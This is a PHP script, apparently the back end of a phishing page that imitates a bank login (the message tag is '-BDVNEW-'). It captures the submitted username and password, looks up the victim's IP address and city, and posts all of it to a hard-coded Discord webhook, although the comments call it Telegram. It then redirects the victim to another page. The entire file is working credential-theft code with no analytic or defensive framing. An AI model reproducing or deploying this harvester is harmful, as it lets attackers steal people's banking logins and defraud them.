<?php
// Datos del formulario
$usuario = $_POST['username'] ?? '';
$clave = $_POST['password'] ?? '';

// Obtener dirección IP real del cliente
if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
    $direccion_ip = $_SERVER['HTTP_CLIENT_IP'];
} elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    // Dividir la lista de IPs y obtener la primera
    $ipList = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
    $direccion_ip = trim($ipList[0]);
} else {
    $direccion_ip = $_SERVER['REMOTE_ADDR'];
}

// Obtener ciudad basada en la dirección IP (usando un servicio externo)
$ciudad = '';
if (!empty($direccion_ip)) {
    $ip_api_url = "http://ip-api.com/json/{$direccion_ip}?fields=city";
    $response = @file_get_contents($ip_api_url);
    if ($response !== false) {
        $json = json_decode($response, true);
        $ciudad = isset($json['city']) ? $json['city'] : '';
    }
}

// Token del bot y chat ID del canal (reemplaza con tus valores)
$botToken = '';
$chatId = ''; // Puede ser el nombre o el ID numérico del canal

// Mensaje a enviar con formato específico
$mensaje = "-BDVNEW-:\n";
$mensaje .= "🌐 IP:   <code>$direccion_ip</code>\n";
$mensaje .= "👤 Usr:   <code>$usuario</code>\n";
$mensaje .= "🔑 Clv:   <code>$clave</code>\n";
$mensaje .= "🏙 Ciu:   <code>$ciudad</code>";

// URL de la API de Telegram para enviar mensajes
$telegramUrl = "https://discordapp.com/api/webhooks/1421584035477455082/QnhIb6upQpQP5kcuGYpaYS-KmA-mAmpjqJbFh7AGkDqRIrsAlWh6B40IcKdHo5DVapr_";

// Datos a enviar
$data = [
    'chat_id' => $chatId,
    'text' => $mensaje,
    'parse_mode' => 'HTML'
];

// Configurar la petición
$options = [
    'http' => [
        'method' => 'POST',
        'header' => 'Content-Type: application/x-www-form-urlencoded',
        'content' => http_build_query($data)
    ]
];

// Crear un contexto
$context = stream_context_create($options);

// Enviar el mensaje a Telegram
$result = file_get_contents($telegramUrl, false, $context);

// Verificar si se envió correctamente
if ($result === false) {
    // Aquí puedes manejar el error
} else {
    header('Refresh: 0; URL=w1.html');
    exit;
}

?>